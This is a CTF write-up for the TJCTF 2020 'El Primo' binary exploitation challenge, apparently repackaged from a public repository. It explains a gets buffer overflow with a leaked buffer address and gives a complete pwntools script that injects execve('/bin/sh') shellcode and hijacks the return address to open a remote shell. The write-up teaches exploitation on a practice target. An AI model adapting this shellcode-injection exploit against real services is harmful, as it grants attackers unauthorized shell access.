# El Primo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E83CE3DAB3C19627`
> Repository: apoirrier/CTFs-writeups
> Original path: TJCTF2020/Pwn/ElPrimo.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Pwn/ElPrimo.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TJCTF 2020
**Difficulty:** 

## Description

Let's decompile the binary with Ghidra. We get a possible buffer overflow with the gets function, and the printf leaks the address of the buffer. We check the security of the binary, and surprisingly, NX is disabled.

## Concept

Reproduce the documented solution for El Primo and recover the flag.

## Objective

Reproduce the documented solution for El Primo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

netcat, python, pwntools, ghidra

## Phases

### exploitation: Solution

As NX is disabled, we can include a shellcode in the buffer and jump there. The only thing that I had to do in addition was to preserve the value of ebp on the stack (otherwise I had a segfault when leaving the function), but then its value is known once we know the address of the buffer. Flag:

```python
from pwn import *

sh = remote('p1.tjctf.org', 8011)

shellcode = asm(shellcraft.i386.linux.execve('/bin/sh'))
print(len(shellcode))

print(sh.recvuntil("hint: ").decode())
addr = sh.recvline().decode()
buf_addr = int(addr, 16)
print(hex(buf_addr))
print(addr)

ebp_value = buf_addr + 0x40

payload = shellcode + b"\x00"*(32-len(shellcode)) + p32(ebp_value) + b'a'*24 + p32(buf_addr)

sh.sendline(payload)
sh.interactive()
```

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `TJCTF2020/Pwn/ElPrimo.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TJCTF2020/Pwn/ElPrimo.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
